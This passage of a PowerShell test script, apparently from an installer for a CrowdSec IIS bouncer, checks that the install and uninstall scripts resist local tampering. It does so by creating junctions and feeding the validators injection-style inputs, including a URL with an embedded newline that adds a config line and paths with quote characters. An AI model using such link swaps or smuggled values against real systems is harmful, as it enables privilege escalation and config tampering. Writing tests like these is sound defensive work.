$pathLine = "`$env:Path = [Environment]::SystemDirectory + ';' + [IO.Path]::GetDirectoryName([Environment]::SystemDirectory) + ';' + [Environment]::SystemDirectory + '\WindowsPowerShell\v1.0'"
$modLine = "`$env:PSModulePath = [Environment]::SystemDirectory + '\WindowsPowerShell\v1.0\Modules'"  # the hub script: Windows PowerShell only
$scriptModLine = "`$env:PSModulePath = `$PSHOME + '\Modules;' + [Environment]::SystemDirectory + '\WindowsPowerShell\v1.0\Modules'"
foreach ($s in 'install.ps1', 'uninstall.ps1') {
    $sAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root "scripts\$s"), [ref]$null, [ref]$null)
    $defaultCmds = @(if ($sAst.ParamBlock) { $sAst.ParamBlock.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true) })
    if ($sAst.EndBlock.Statements[0].Extent.Text -ceq $pathLine -and $sAst.EndBlock.Statements[1].Extent.Text -ceq $scriptModLine -and -not $defaultCmds) { "ok   $s sets a System32-only PATH and module path before any command" }
    else { $fail++; "FAIL $s must set `$env:Path and then `$env:PSModulePath to the system folders as its first statements, with no command in a param default" }
    # Commands inside cmd /c strings: only reg.exe and cscli, both by full path.
    $badCmd = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^& \$CmdExe ' }, $true) |
        Where-Object { $_.CommandElements.Count -ne 3 -or $_.CommandElements[1].Extent.Text -ne '/c' -or $_.CommandElements[2].Extent.Text -notmatch '^"(\$RegExe |`"\$Cscli`" )' } | ForEach-Object { $_.Extent.Text })
    if (-not $badCmd) { "ok   $s cmd /c lines run full-path tools only" } else { $fail++; "FAIL $s cmd /c line without a full-path tool: $($badCmd -join ' ;; ')" }
}
$hubAt2 = $iText.IndexOf('$hubTouched = $true')
$hubPath = $iText.IndexOf("$pathLine`r`n$modLine".Replace('$env:', '`$env:'), [Math]::Max(0, $hubAt2))
if ($hubAt2 -ge 0 -and $hubPath -gt $hubAt2 -and $hubPath -lt $iText.IndexOf('function Stop-WithEvent', $hubAt2)) { 'ok   install.ps1 hub script sets a System32-only PATH and module path first' }
else { $fail++; 'FAIL install.ps1 hub script must set a System32-only PATH and module path before its first command' }
# A failed reinstall must not leave a kept (admin-only) config readable by IIS_IUSRS again.
if ($iText -match 'if \(\$configExisted\) \{ \$prevAcl = Get-Acl -LiteralPath \$ConfigPath \}' -and $iText -match 'Set-Acl -LiteralPath \$ConfigPath -AclObject \$prevAcl') { 'ok   install.ps1 rollback restores a kept config''s ACL' }
else { $fail++; 'FAIL install.ps1 rollback must restore the ACL of a kept config' }
# While the module is registered a deleted config lets a user plant one: the messages must not say to delete it.
if ($iText -notmatch 'or delete it, and rerun') { 'ok   install.ps1 does not tell the admin to delete a kept config' }
else { $fail++; 'FAIL install.ps1 tells the admin to delete the kept config while the module is registered' }
# uninstall.ps1 without -RemoveConfig: once the module is gone, the kept key is no longer readable by IIS_IUSRS.
$uText = Get-Content -Raw (Join-Path $root 'scripts\uninstall.ps1')
$keep = $uText.IndexOf('Write-Host "Kept $ConfigPath (use -RemoveConfig to delete it)"')
$blk = if ($keep -ge 0) { $uText.Substring($keep, [Math]::Min(3000, $uText.Length - $keep)) } else { '' }
if ($blk -match 'if \(\$cfgDirOk -and -not \$registered\)' -and $blk -match "foreach \(\`$sid in 'S-1-5-18', 'S-1-5-32-544'\)" -and $blk -match 'SetAccessRuleProtection\(\$true, \$false\)' -and $blk -match 'Set-Acl -LiteralPath \$ConfigPath' -and $blk -notmatch 'S-1-5-32-568' -and
    $blk -match '\$owner -notin \$trusted' -and $blk -match '& \$Fsutil hardlink list \$ConfigPath' -and
    $blk.IndexOf('& $Fsutil hardlink list') -lt $blk.IndexOf('Set-Acl -LiteralPath')) { 'ok   uninstall.ps1 drops IIS_IUSRS from a kept config once the module is gone' }
else { $fail++; 'FAIL uninstall.ps1 must make a kept config admin-only once the module is unregistered' }

# 5. Order checks: every iisreset is followed by a $LASTEXITCODE check, and install.ps1 deletes its backups
#    (the commit) only after the scheduled task is registered, outside the transaction's try block.
foreach ($s in 'install.ps1', 'uninstall.ps1') {
    $sAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root "scripts\$s"), [ref]$null, [ref]$null)
    $resets = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^& \$IisReset ' }, $true))
    if (-not $resets) { $fail++; "FAIL iisreset: no calls found in $s" }
    # System tools by full path only: run as SYSTEM, a bare name is looked up in the current folder and the machine PATH.
    $bare = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -match '^(iisreset|cmd|reg|fsutil|appcmd|cscli|crowdsec|powershell|pwsh|icacls|takeown|sc|net|schtasks|wevtutil)(\.exe)?$' }, $true) | ForEach-Object { $_.Extent.Text })
    $want = if ($s -eq 'install.ps1') { 'IisReset', 'CmdExe', 'RegExe', 'Fsutil' } else { 'IisReset', 'CmdExe', 'Fsutil' }
    $defs = @(foreach ($v in $want) { $sAst.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq "`$$v" -and $n.Right.Extent.Text -match "^Join-Path \`$WinDir 'System32\\\w+\.exe'$" }, $true) })
    if (-not $bare -and $defs.Count -eq $want.Count) { "ok   $s runs system tools by full path" } else { $fail++; "FAIL $s runs a system tool by bare name or lacks the System32 paths: $($bare -join ' ;; ')" }
    foreach ($r in $resets) {
        $stmt = $r.Parent  # the pipeline 'iisreset ... | Out-Null'
        $list = @($stmt.Parent.Statements)
        $next = $list[[array]::IndexOf($list, $stmt) + 1]
        if ($next -and $next.Extent.Text -match 'LASTEXITCODE') { "ok   $s checks $($r.Extent.Text)" }
        else { $fail++; "FAIL $s does not check `$LASTEXITCODE right after $($r.Extent.Text)" }
        # IIS that was stopped stays stopped: /stop only when a service ran ($wasUp as a plain -and operand,
        # not negated or inside another test), and no /start, which also starts services an admin stopped.
        if ($r.Extent.Text -notmatch '/stop') { $fail++; "FAIL $s runs $($r.Extent.Text); start only the recorded services"; continue }
        $guarded = $false
        for ($p = $r.Parent; $p; $p = $p.Parent) {
            if ($p -is [System.Management.Automation.Language.IfStatementAst] -and
                $p.Clauses[0].Item1.Extent.Text -match '(^|-and\s+)\$wasUp\s*(-and\b|$)') { $guarded = $true }
        }
        if ($guarded) { "ok   $s runs $($r.Extent.Text) only if `$wasUp" } else { $fail++; "FAIL $s runs $($r.Extent.Text) without checking `$wasUp" }
    }
    # WOW64: a 32-bit host must stop before any path is checked (it sees the redirected System32).
    $sText = $sAst.Extent.Text
    $g = $sText.IndexOf('-not [Environment]::Is64BitProcess')
    if ($g -ge 0 -and $g -lt $sText.IndexOf('Test-Path')) { "ok   $s refuses a 32-bit host first" } else { $fail++; "FAIL $s must refuse a 32-bit host before any Test-Path" }
    $starts = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Start-Service' }, $true))
    if ($starts.Count -eq 1 -and $starts[0].Extent.Text -match '^Start-Service \$iisUp\b') { "ok   $s starts only the services that ran" }
    else { $fail++; "FAIL $s must restart IIS with one 'Start-Service `$iisUp'" }
}
# uninstall.ps1 deletes leftovers in a folder users may write to: no links, exact names, no recursion there.
$uText = Get-Content -Raw (Join-Path $root 'scripts\uninstall.ps1')
# Except in Get-UntrustedItem, which deletes nothing and has to name links.
$gci = @([regex]::Matches($uText.Replace($fns['Get-UntrustedItem'].Extent.Text, ''), '(?m)Get-ChildItem[^\r\n]*') | ForEach-Object { $_.Value })
if ($gci.Count -ge 2 -and -not @($gci | Where-Object { $_ -notmatch '-Attributes !ReparsePoint' })) { 'ok   uninstall.ps1 lists no reparse points' }
else { $fail++; "FAIL uninstall.ps1: every Get-ChildItem needs -Attributes !ReparsePoint: $gci" }
if ($uText -match "-Filter 'eventlog-backup" -or $uText -notmatch '\[IO\.File\]::Delete\(\$f\)') { $fail++; 'FAIL uninstall.ps1: Event Log exports must be matched by exact name and removed with File.Delete' }
else { 'ok   uninstall.ps1 removes Event Log exports with File.Delete' }
# uninstall.ps1 keeps the DLLs (and IIS running) while the module is still registered: a missing image fails every pool.
$stopIf = $uText -match '(?m)^if \(\$wasUp[^\r\n]*\$delDlls[^\r\n]*\) \{' -and $uText -notmatch '(?m)^if \(\$wasUp[^\r\n]*\$dlls\b'
if ($stopIf -and $uText -match '\$delDlls = @\(if \(-not \$registered\) \{ \$dlls \}\)' -and $uText -match '\$paths = @\(\$InstallDir\) \+ \$delDlls ') {
    'ok   uninstall.ps1 keeps the DLLs while the module is registered'
} else { $fail++; 'FAIL uninstall.ps1 must delete DLLs and stop IIS only via $delDlls (empty when $registered)' }
# install.ps1 creates the bouncers folder with its locked ACL in one call (a user could open or swap one that is locked later),
# and leaves the ACL of an existing folder alone (siblings keep their access).
if (-not $fns['New-LockedDirectory']) { }  # reported above
elseif ($iText -match 'Set-(Locked)?Acl[^\r\n]*\$ConfigDir\b' -or $iText -match 'New-Item[^\r\n]*\$ConfigDir(?!\))') { $fail++; 'FAIL install.ps1 must create the bouncers folder only with New-LockedDirectory, and never replace its ACL' }
else {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "ld-$([guid]::NewGuid())"
    New-Item -ItemType Directory "$tmp\old" | Out-Null
    $old = (Get-Acl -LiteralPath "$tmp\old").Sddl
    New-LockedDirectory "$tmp\old"
    if ((Get-Acl -LiteralPath "$tmp\old").Sddl -ceq $old) { 'ok   New-LockedDirectory keeps the ACL of an existing folder' } else { $fail++; 'FAIL New-LockedDirectory changed the ACL of an existing folder' }
    if (([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        New-LockedDirectory "$tmp\new"
        $a = Get-Acl -LiteralPath "$tmp\new"
        $ids = @($a.GetAccessRules($true, $true, [Security.Principal.SecurityIdentifier]) | ForEach-Object { "$($_.IdentityReference.Value) $([int]$_.InheritanceFlags)" } | Sort-Object)
        if ($a.AreAccessRulesProtected -and ($ids -join ',') -eq 'S-1-5-18 3,S-1-5-32-544 3,S-1-5-32-568 0' -and
            $a.GetOwner([Security.Principal.SecurityIdentifier]).Value -eq 'S-1-5-32-544') { 'ok   New-LockedDirectory creates the folder with the locked ACL' }
        else { $fail++; "FAIL New-LockedDirectory ACL: owner $($a.Owner), rules $($ids -join ',')" }
    } elseif ($env:GITHUB_ACTIONS) { $fail++; 'FAIL New-LockedDirectory ACL check skipped: the CI runner is not elevated' }
    else { 'skip New-LockedDirectory ACL check (not elevated)' }
    Remove-Item -LiteralPath $tmp -Recurse
}
# A user with write rights on an EMPTY folder can turn it into a junction in place. An open file in it prevents that, and its real path shows
# that no link was in the way. The folder is under the repo: the runner's TEMP is an 8.3 path, which fsutil spells out.
if ($fns['Open-FolderAnchor']) {
    $Fsutil = Join-Path ([Environment]::SystemDirectory) 'fsutil.exe'; $Subst = $substExe = Join-Path ([Environment]::SystemDirectory) 'subst.exe'
    $tmp = Join-Path $root "tests\anchor-$([guid]::NewGuid())"
    New-Item -ItemType Directory "$tmp\pd\cs\bouncers", "$tmp\elsewhere" | Out-Null
    cmd /c "mklink /J `"$tmp\pd\cs\link`" `"$tmp\elsewhere`"" | Out-Null
    cmd /c "mklink /J `"$tmp\moved`" `"$tmp\pd`"" | Out-Null
    $got = foreach ($c in @("$tmp\pd", 'bouncers'), @("$tmp\pd", 'link'), @("$tmp\moved", 'bouncers')) {
        $ProgramData = $c[0]; $dir = Join-Path $ProgramData "cs\$($c[1])"
        try {
            $h = Open-FolderAnchor $dir
            $held = @(Get-ChildItem -LiteralPath $dir -Force).Count
            $moved = try { [IO.Directory]::Move($dir, "$dir-m"); 'renamed' } catch { 'stays' }
            $h.Dispose(); "$held $moved"
        } catch { 'refused' }
        @(Get-ChildItem -LiteralPath $dir -Force).Count
    }
    if (($got -join ',') -eq '1 stays,0,refused,0,1 stays,0') { 'ok   Open-FolderAnchor holds a real folder in place, refuses one behind a link and leaves no file' }
    else { $fail++; "FAIL Open-FolderAnchor (real, junction, ProgramData moved with a junction): $($got -join ',')" }
    # A second letter for the same volume (subst) is no link; a letter that subst does not explain may be the volume a junction led to.
    $ProgramData = "$tmp\pd"
    $letter = @([char[]](90..68) | Where-Object { [IO.Directory]::GetLogicalDrives() -notcontains "${_}:\" })[0]
    & $substExe "${letter}:" ($tmp.Substring(0, 2) + '\')
    $got = foreach ($Subst in $substExe, { }) { try { (Open-FolderAnchor "$tmp\pd\cs\bouncers").Dispose(); 'ok' } catch { if ("$_" -match "${letter}:") { 'refused' } else { "$_" } } }
    & $substExe "${letter}:" /D
    if (($got -join ',') -eq 'ok,refused') { 'ok   Open-FolderAnchor accepts a subst drive of the same volume, and names any other drive that shows the file' }
    else { $fail++; "FAIL Open-FolderAnchor with a subst drive (known to subst, not): $($got -join ',')" }
    cmd /c "rmdir `"$tmp\pd\cs\link`" `"$tmp\moved`""
    Remove-Item -LiteralPath $tmp -Recurse -Force
    Remove-Variable ProgramData
}
# uninstall.ps1's appcmd removals fail when the entry is absent; 5.1 + Stop throws on their stderr outside a try.
$uAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'scripts\uninstall.ps1'), [ref]$null, [ref]$null)
$uCalls = @($uAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^& \$AppCmd' }, $true))
if (-not $uCalls) { $fail++; 'FAIL uninstall.ps1: no appcmd calls found' }
foreach ($c in $uCalls) {
    $inTry = $false
    for ($p = $c.Parent; $p; $p = $p.Parent) { if ($p -is [System.Management.Automation.Language.TryStatementAst]) { $inTry = $true } }
    if ($inTry) { "ok   uninstall.ps1 guards $($c.Extent.Text)" } else { $fail++; "FAIL uninstall.ps1: $($c.Extent.Text) is not in a try" }
}
# Under IIS Shared Configuration appcmd edits the farm-wide file: both scripts refuse it before any appcmd call.
foreach ($s in 'install.ps1', 'uninstall.ps1') {
    $sAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root "scripts\$s"), [ref]$null, [ref]$null)
    $fn = $sAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Test-SharedConfig' }, $true)
    $guard = $sAst.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -match '^Test-SharedConfig ' -and $n.Clauses[0].Item2.Extent.Text -match '^\{\s*(#[^\n]*\n\s*)*throw ' }, $true)
    $first = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.Extent.Text -match '^(& \$AppCmd|Invoke-AppCmd|Remove-AppCmdEntry)\b' }, $true) | ForEach-Object { $_.Extent.StartOffset } | Sort-Object)[0]
    if ($fn -and $fns['Test-SharedConfig'] -and $fn.Extent.Text -ceq $fns['Test-SharedConfig'].Extent.Text -and $guard -and $guard.Parent -eq $sAst.EndBlock -and $null -ne $first -and $guard.Extent.EndOffset -lt $first) {
        "ok   $s refuses Shared Configuration before any appcmd call"
    } else { $fail++; "FAIL $s must define install.ps1's Test-SharedConfig and throw on it at top level before any appcmd call" }
}
# Set-LockedAcl on the shared bouncers folder must not pass IIS_IUSRS read down to other bouncers' files.
$lockFn = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Set-LockedAcl' }, $true)
if (-not $lockFn) { $fail++; 'FAIL Set-LockedAcl not found in install.ps1' }
else {
    . ([scriptblock]::Create($lockFn.Extent.Text))
    function Set-Acl { param($LiteralPath, $AclObject) $script:lockedAcl = $AclObject }  # stub: no admin rights needed
    foreach ($dir in $true, $false) {
        $script:lockedAcl = $null
        Set-LockedAcl 'x' -Directory:$dir
        $rules = @($script:lockedAcl.GetAccessRules($true, $false, [Security.Principal.SecurityIdentifier]))
        $iis = @($rules | Where-Object { $_.IdentityReference.Value -eq 'S-1-5-32-568' })
        $ok = $rules.Count -eq 3 -and $iis.Count -eq 1 -and $iis[0].InheritanceFlags -eq 'None' -and $script:lockedAcl.AreAccessRulesProtected
        if ($ok) { "ok   Set-LockedAcl -Directory:$dir gives IIS_IUSRS no inheritable access" }
        else { $fail++; "FAIL Set-LockedAcl -Directory:${dir}: $($rules | ForEach-Object { "$($_.IdentityReference) $($_.InheritanceFlags)" })" }
    }
    # The hub script: an app pool that may read it can hold it open without sharing, and the daily task could not start.
    $script:lockedAcl = $null
    try { Set-LockedAcl 'x' -AdminOnly } catch { Write-Verbose "$_" }
    $ids = if ($script:lockedAcl) { @($script:lockedAcl.GetAccessRules($true, $false, [Security.Principal.SecurityIdentifier]) | ForEach-Object { $_.IdentityReference.Value }) }
    if (($ids -join ',') -eq 'S-1-5-18,S-1-5-32-544') { 'ok   Set-LockedAcl -AdminOnly leaves out IIS_IUSRS' } else { $fail++; "FAIL Set-LockedAcl -AdminOnly: $($ids -join ',')" }
    Remove-Item function:Set-Acl
}
$reg = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Register-ScheduledTask' }, $true)
$del = @($calls | Where-Object { $_.Extent.Text -match '^Invoke-AppCmd delete backup' })
$inTry = $false
if ($del -and $reg) {  # inside the try that also holds the task registration = the transaction
    for ($p = $del[0].Parent; $p; $p = $p.Parent) {
        if ($p -is [System.Management.Automation.Language.TryStatementAst] -and $p.Extent.StartOffset -lt $reg.Extent.StartOffset -and $p.Extent.EndOffset -gt $reg.Extent.EndOffset) { $inTry = $true }
    }
}
if ($reg -and $del.Count -eq 1 -and $reg.Extent.StartOffset -lt $del[0].Extent.StartOffset -and -not $inTry) { 'ok   install.ps1 commits after the scheduled task' }
else { $fail++; 'FAIL install.ps1: delete backup must come after Register-ScheduledTask, outside the transaction' }
# Ctrl+C skips catch blocks: the rollback (appcmd restore backup) must be in the transaction's finally.
$tx = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.TryStatementAst] -and $reg -and
    $n.Body.Extent.StartOffset -lt $reg.Extent.StartOffset -and $n.Body.Extent.EndOffset -gt $reg.Extent.EndOffset }, $true)
$restore = @($calls | Where-Object { $_.Extent.Text -match '^Invoke-AppCmd restore backup' })
if ($tx -and $tx.Finally -and $restore.Count -eq 1 -and $tx.Finally.Extent.StartOffset -lt $restore[0].Extent.StartOffset -and
    $tx.Finally.Extent.EndOffset -gt $restore[0].Extent.EndOffset) { 'ok   install.ps1 rolls back in finally (also on Ctrl+C)' }
else { $fail++; 'FAIL install.ps1: the rollback must be in the transaction''s finally block' }
# The bouncers folder is anchored before the transaction touches it and until the rollback has deleted what it wrote there.
if ($tx -and $tx.Body.Statements[0].Extent.Text -eq '$anchor = Open-FolderAnchor $ConfigDir' -and
    $iText.IndexOf('$anchor.Dispose()') -gt $iText.IndexOf('[IO.File]::Delete($ConfigPath)') -and $iText.IndexOf('$anchor.Dispose()') -lt $tx.Finally.Extent.EndOffset -and
    $iText.IndexOf('$anchor.Dispose()') -eq $iText.LastIndexOf('$anchor.Dispose()')) { 'ok   install.ps1 anchors the bouncers folder for the whole transaction and rollback' }
else { $fail++; 'FAIL install.ps1 must open the folder anchor as the transaction''s first step and close it after the rollback' }
# ARM64 runs x64 PowerShell emulated: the native CPU (registry) must be AMD64, checked before any file is touched.
$a = $iText.IndexOf('.PROCESSOR_ARCHITECTURE')
if ($a -ge 0 -and $a -lt $iText.IndexOf('Assert-PeDll $t.src') -and $iText -match "\`$osArch -ne 'AMD64'\) \{ throw") { 'ok   install.ps1 refuses non-x64 Windows' }
else { $fail++; 'FAIL install.ps1 must refuse a native CPU other than AMD64 before installing' }
# A .bak that differs from the DLL (an incomplete rollback's restore source, or an uncleaned committed install) is refused before the transaction deletes it.
$h = $iText.IndexOf('Get-FileHash -LiteralPath $t.bak')
if ($h -ge 0 -and $h -lt $iText.IndexOf('Remove-Item -LiteralPath $t.bak')) { 'ok   install.ps1 keeps a .bak that differs from the DLL' }
else { $fail++; 'FAIL install.ps1 must refuse a differing .bak before deleting it' }
# A kept config's last api_key is checked like a new one.
if ($iText -match 'Assert-ApiKey \$cfgKey\[-1\]' -and $iText -match 'if \(-not \$cfgKey\) \{ throw') { 'ok   install.ps1 checks a kept config''s api_key' }
else { $fail++; 'FAIL install.ps1 must check the kept config''s last api_key' }
# -Enforce rewrites the text ParseConfig sees (not a BOM-sniffing ReadAllText), and the written file must still hold the key.
if ($iText -match 'ConvertTo-LogOnlyFalse \$prevText \}' -and $iText -notmatch 'ReadAll(Text|Lines)\(\$ConfigPath\)' -and
    $iText -match '\$afterKey = @\(Get-ConfigValue \$after ''api_key''\)' -and $iText -match 'if \(-not \$afterKey -or \$afterKey\[-1\] -cne \$key\) \{ throw') { 'ok   install.ps1 -Enforce keeps the api_key the module reads' }
else { $fail++; 'FAIL install.ps1 -Enforce must rewrite $prevText and re-check api_key in the written file' }
# The rollback deletes a new config only once this run created it, and never a folder or link a user put there.
$nl = $iText.IndexOf('New-LockedFile $ConfigPath')
$ct = $iText.IndexOf('$configTouched = $true')
if ($nl -ge 0 -and $ct -gt $nl -and $iText -notmatch 'Remove-Item -LiteralPath \$ConfigPath' -and $iText -match '\[IO\.File\]::Delete\(\$ConfigPath\)') { 'ok   install.ps1 rollback deletes only a config file it created' }
else { $fail++; 'FAIL install.ps1: set $configTouched after New-LockedFile, delete the config with [IO.File]::Delete only' }
# Event Log exports go to the locked install folder (the rollback reg-imports them as SYSTEM), not the bouncers folder.
$exp = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq '$f' -and $n.Right.Extent.Text -match 'eventlog-backup-' }, $true))
$lockAt = $iText.IndexOf("    Set-LockedAcl `$InstallDir -Directory`n")
if ($lockAt -lt 0) { $lockAt = $iText.IndexOf("    Set-LockedAcl `$InstallDir -Directory`r`n") }
if ($exp.Count -eq 1 -and $exp[0].Right.Extent.Text -match '^Join-Path \$InstallDir "eventlog-backup-' -and $lockAt -ge 0 -and $lockAt -lt $exp[0].Extent.StartOffset) { 'ok   install.ps1 writes Event Log exports to the locked install folder' }
else { $fail++; 'FAIL install.ps1 must write Event Log exports into $InstallDir after locking its ACL' }
# -AppsecUrl and the HKLM paths go into one-line config values and single-quoted hub script paths.
$urlIf = $ast.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -match '^\$AppsecUrl -cnotmatch ' }
if ($urlIf) {
    $rx = $urlIf.Clauses[0].Item1.Find({ param($n) $n -is [System.Management.Automation.Language.StringConstantExpressionAst] }, $true).Value
    $got = @('http://127.0.0.1:7422/', 'https://h:1/x', "http://a/`nlog_only: true", 'file:///c:/x', "http://a/'x", 'http://a/ #x' | ForEach-Object { $_ -cmatch $rx })
} else { $got = @() }
if (($got -join ',') -eq 'True,True,False,False,False,False') { 'ok   install.ps1 accepts only a single-line http(s) -AppsecUrl' } else { $fail++; "FAIL install.ps1 -AppsecUrl check: $($got -join ',')" }
$qIfs = @($ast.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -match '^\$Program(Data|Files) -isnot \[string\]' })
$qGot = @(foreach ($q in $qIfs) { $v = [regex]::Match($q.Clauses[0].Item1.Extent.Text, '^\$(\w+)').Groups[1].Value; foreach ($p in 'C:\Program Files', "C:\Pro'g", "C:\Pro$([char]0x2019)g", "C:\Pro$([char]0x201B)g") {
    Set-Variable -Name $v -Value $p; [bool](& ([scriptblock]::Create($q.Clauses[0].Item1.Extent.Text))) } })
if ($qIfs.Count -eq 2 -and ($qGot -join ',') -eq 'False,True,True,True,False,True,True,True') { 'ok   install.ps1 refuses ASCII and curly single quotes in the HKLM ProgramData/ProgramFilesDir paths' }
else { $fail++; "FAIL install.ps1 must refuse single quotes (also U+2018-U+201B) in ProgramData and ProgramFilesDir: $($qGot -join ',')" }
Remove-Variable ProgramData, ProgramFiles -ErrorAction SilentlyContinue
# A kept bouncers folder (or its parent) whose ACL lets others delete or rename files gets a warning: the rule filter on
# synthetic entries and on ProgramData's real ACL (the default the folders inherit), and its use on both folders.
$wfn = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Test-WeakAce' }, $true)
$trAst = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq '$trusted' }, $true)
$weakAst = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq '$weak' }, $true)
# At top level: it must also run when the installer has just created the folder.
if ($wfn -and $trAst -and $weakAst -and $weakAst -in $ast.EndBlock.Statements -and $weakAst.Right.Extent.Text -match '^@\(foreach \(\$d in \$ConfigDir, \(Split-Path \$ConfigDir\)\)' -and $weakAst.Right.Extent.Text -match 'Where-Object \{ Test-WeakAce \$_ \}') {
    . ([scriptblock]::Create($trAst.Extent.Text + "`n" + $wfn.Extent.Text))
    $ace = { param($sid, $rights, $inh = 'None', $type = 'Allow') # Generic bits (as an inherit-only ACE can hold them) cannot go through FileSystemAccessRule's constructor: a stand-in rule.
        [pscustomobject]@{ IdentityReference = [Security.Principal.SecurityIdentifier]$sid; AccessControlType = [Security.AccessControl.AccessControlType]$type
            FileSystemRights = $(if ($rights -is [int]) { $rights } else { [int][Security.AccessControl.FileSystemRights]$rights }); InheritanceFlags = [Security.AccessControl.InheritanceFlags]$inh } }
    $cases = @(
        @((& $ace 'S-1-5-11' 'DeleteSubdirectoriesAndFiles'), $true), @((& $ace 'S-1-5-11' 'ChangePermissions'), $true), @((& $ace 'S-1-1-0' 'TakeOwnership'), $true),
        @((& $ace 'S-1-5-11' 'Delete'), $true), @((& $ace 'S-1-5-32-545' 0x10000000), $true), @((& $ace 'S-1-5-32-545' 0x40000000), $true),
        @((& $ace 'S-1-5-32-545' 'WriteData, AppendData' 'ObjectInherit'), $true), @((& $ace 'S-1-5-32-545' 'WriteData, AppendData' 'ContainerInherit'), $false),
        @((& $ace 'S-1-5-32-545' 'ReadAndExecute' 'ContainerInherit, ObjectInherit'), $false), @((& $ace 'S-1-3-0' 'FullControl' 'ContainerInherit, ObjectInherit'), $false),
        @((& $ace 'S-1-5-32-544' 'FullControl'), $false), @((& $ace 'S-1-5-18' 'FullControl'), $false), @((& $ace 'S-1-1-0' 'FullControl' 'None' 'Deny'), $false))
    $bad = @(foreach ($c in $cases) { if ((Test-WeakAce $c[0]) -ne $c[1]) { "$($c[0].IdentityReference) $($c[0].FileSystemRights) $($c[0].InheritanceFlags) $($c[0].AccessControlType)" } })
    $onPd = @((Get-Acl -LiteralPath $env:ProgramData).GetAccessRules($true, $true, [Security.Principal.SecurityIdentifier]) | Where-Object { Test-WeakAce $_ } | ForEach-Object { $_.IdentityReference.Value })
    if (-not $bad -and -not $onPd) { 'ok   install.ps1 warns about entries that let others delete or rename in the bouncers folder or its parent (not the ProgramData default)' }
    else { $fail++; "FAIL install.ps1 Test-WeakAce: wrong on '$($bad -join '; ')', flags ProgramData '$($onPd -join ',')'" }
} else { $fail++; 'FAIL install.ps1: Test-WeakAce must filter the ACLs of $ConfigDir and its parent' }
# uninstall.ps1 decides "still registered" from the appcmd listing: run it against a stand-in appcmd.
$regIf = $uAst.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq 'Test-Path $AppCmd' }
$regSet = $uAst.EndBlock.Statements | Where-Object { $_.Extent.Text -match '^\$registered = \[bool\]\$left' }
if ($regIf -and $regSet) {
    $stub = Join-Path ([IO.Path]::GetTempPath()) "appcmd-$([guid]::NewGuid()).cmd"
    Set-Content -LiteralPath $stub -Encoding Ascii -Value @(
        '@if "%STUB%"=="fail" exit /b 1',
        '@if "%STUB%"=="name" echo ^<add name="CrowdSecAppSecBouncer" image="x.dll" /^>',
        '@if "%STUB%"=="dll" echo ^<add name="Other" image="C:\Windows\System32\inetsrv\crowdsec-iis-bouncer.dll" /^>',
        '@exit /b 0')
    $regOf = { param($mode) $env:STUB = $mode; $Name = 'CrowdSecAppSecBouncer'; $AppCmd = $stub; $left = @()
        . ([scriptblock]::Create($regIf.Extent.Text + "`n" + $regSet.Extent.Text)) 6>$null; $registered }
    $got = @('name', 'dll', 'fail', 'none' | ForEach-Object { & $regOf $_ })
    Remove-Item Env:\STUB; Remove-Item -LiteralPath $stub
    if (($got -join ',') -eq 'True,True,True,False') { 'ok   uninstall.ps1 counts the module registered when listed by name or DLL, or when appcmd fails' }
    else { $fail++; "FAIL uninstall.ps1 registration check (name, dll, appcmd fails, absent): $($got -join ',')" }
} else { $fail++; 'FAIL uninstall.ps1: registration check or $registered not found' }
# uninstall.ps1 deletes in the config folder only when it and its parent are real admin-owned folders.
$tf = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Test-TrustedFolder' }, $true)
$tr = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq '$trusted' }, $true)
if (-not $tf -or -not $tr) { $fail++; 'FAIL uninstall.ps1: Test-TrustedFolder or $trusted not found' }
else {
    . ([scriptblock]::Create($tr.Extent.Text + "`n" + $tf.Extent.Text))
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "tf-$([guid]::NewGuid())"
    $j = "$tmp-j"
    New-Item -ItemType Directory $tmp | Out-Null
    $mine = "$tmp-mine"  # a folder the current user owns (users can create the bouncers folder)
    New-Item -ItemType Directory $mine | Out-Null
